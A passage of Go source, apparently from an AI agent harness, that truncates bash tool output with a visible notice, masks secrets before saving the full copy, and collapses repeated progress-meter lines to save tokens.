	// failure clampToolContent's own comment warns about. A notice the reader
	// does not see is not a notice. The last lines of a result are the ones a
	// model weighs most, so that is where it goes.
	// GORILLA FIX (2026-10-05): mask BEFORE the copy is saved. The full output
	// was written to disk raw and the model was then told to search that file
	// with find, whose output is not shape-masked: a secret in the cut middle
	// could be fetched back out by the very notice meant to help.
	spillCopy, _ := MaskSecrets(BashToolName, content)
	notice := spillNotice(spillOutput("bash", spillCopy))
	tail := fmt.Sprintf("\n\n[OUTPUT TRUNCATED: %d lines from the MIDDLE are not shown above. "+
		"Do not conclude that something is absent from this output: it may be in the part not shown.%s]",
		truncatedLinesCount, notice)
	return fmt.Sprintf("%s\n\n... [%d lines truncated here; see the note at the end] ...\n\n%s%s",
		start, truncatedLinesCount, end, tail)
}

func countLines(s string) int {
	if s == "" {
		return 0
	}
	return len(strings.Split(s, "\n"))
}

// progressLineRe is a git/curl style meter line: "Updating files:  67% (3101/4582)".
var progressLineRe = regexp.MustCompile(`\d+% ?(\(\d+/\d+\)|\[)`)

// collapseProgress keeps the last state of every progress meter. A meter that
// redraws itself with a carriage return is one line (its last text); a run of
// consecutive meter lines that differ only by their numbers is the last of them.
// Each one is tokens the model pays for on every later turn, for no information.
func collapseProgress(s string) string {
	if !strings.Contains(s, "\r") && !progressLineRe.MatchString(s) {
		return s
	}
	s = strings.ReplaceAll(s, "\r\n", "\n")
	lines := strings.Split(s, "\n")
	out := make([]string, 0, len(lines))
	for _, l := range lines {
		if i := strings.LastIndex(l, "\r"); i >= 0 {
			segs := strings.Split(l, "\r")
			l = ""
			for j := len(segs) - 1; j >= 0; j-- {
				if strings.TrimSpace(segs[j]) != "" {
					l = segs[j]
					break
				}
			}
		}
		if n := len(out); n > 0 && progressLineRe.MatchString(l) && progressLineRe.MatchString(out[n-1]) &&
			progressPrefix(l) == progressPrefix(out[n-1]) {
			out[n-1] = l
			continue
		}
		out = append(out, l)
	}
	return strings.Join(out, "\n")
}

// progressPrefix is the text before the first digit run: the meter's name.
func progressPrefix(l string) string {
	if i := strings.IndexAny(l, "0123456789"); i >= 0 {
		return strings.TrimSpace(l[:i])
	}
	return l
}
